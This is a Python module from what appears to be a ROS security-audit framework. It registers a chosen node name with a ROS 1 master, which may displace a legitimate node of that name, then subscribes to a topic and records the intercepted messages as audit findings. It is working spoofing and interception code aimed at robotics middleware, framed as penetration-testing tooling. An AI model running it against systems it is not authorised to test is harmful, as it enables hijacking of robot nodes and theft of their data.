"""Register a node name in ROS 1 and listen to the specified topic.

If the chosen name matches another node, the master may replace its
registration. The module does not verify that replacement or republish messages."""
from __future__ import annotations

import json
import os
import time
from typing import Any

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
)


class ROS1NodeSpoofModule(AttackModule):
    MODULE_NAME = "ros1_node_spoof"
    ROS_VERSION = "1"
    PHASE = "post"
    DEFAULT_DURATION = 30
    DESCRIPTION = "Registers a node name with the master and listens to a topic; does not verify whether it replaced a legitimate node."
    REQUIRED_PARAMS = ["topic"]
    OPTIONAL_PARAMS = ["spoof_node_name", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")
        if not params.topic:
            raise ValueError("Required parameter 'topic' for interception subscription")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        import rostopic

        os.environ["ROS_MASTER_URI"] = params.master_uri

        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        victim_node = params.spoof_node_name or "rosario_spy"
        self.log.info(f"Registering node '{victim_node}' with the rosmaster")

        intercepted: list[dict[str, Any]] = []

        # Resolve the topic message class
        msg_class, _, _ = rostopic.get_topic_class(params.topic) or (None, None, None)

        def _callback(msg):
            data: dict[str, Any] = {}
            for slot in getattr(msg, "__slots__", []):
                try:
                    data[slot] = str(getattr(msg, slot))
                except Exception:
                    pass
            intercepted.append(data)
            self.log.success(f"Message received on {params.topic}: {data}")

        # With anonymous=False, a name matching another node can
        # displace its registration; this module does not verify that effect.
        rospy.init_node(victim_node.lstrip("/"), anonymous=False)

        if msg_class:
            # rospy keeps an internal reference; no need to assign
            rospy.Subscriber(params.topic, msg_class, _callback, queue_size=10)
            self.log.info(f"Subscription active on {params.topic} for {params.duration_seconds}s")
        else:
            self.log.warning("Could not resolve topic type — registering the node only")

        time.sleep(params.duration_seconds)
        rospy.signal_shutdown("topic listening complete")

        # Only message receipt is confirmed, never the replacement of
        # another node. If the type cannot be resolved, no subscription is attempted.
        if intercepted:
            severity = Severity.CRITICAL
            confidence = "confirmed"
            description = (
                f"Node '{victim_node}' registered with the rosmaster and received "
                f"{len(intercepted)} messages from topic {params.topic}. "
                "It was not verified whether it displaced another node's registration."
            )
        elif not msg_class:
            severity = Severity.INFO
            confidence = "potential"
            description = (
                f"Node '{victim_node}' registered with the rosmaster, but the type of "
                f"could not be resolved for {params.topic} and no subscription was attempted."
            )
        else:
            severity = Severity.MEDIUM
            confidence = "potential"
            description = (
                f"Node '{victim_node}' registered with the rosmaster and subscribed to "
                f"{params.topic}, but received no messages during the listening window. "
                "It was not verified whether it displaced another node's registration."
            )

        findings = [
            Finding(
                title=f"Node registration '{victim_node}'" + (" with messages received" if intercepted else " without messages received"),
                description=description,
                evidence=json.dumps(intercepted[:5], indent=2),
                severity=severity,
                confidence=confidence,
            )
        ]

        self.log.success(f"Listening complete: {len(intercepted)} messages received")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"ROS 1 node registration: {len(intercepted)} messages received on {params.topic}",
            findings=findings,
            raw_output=json.dumps(intercepted, indent=2),
            success=True,
        )
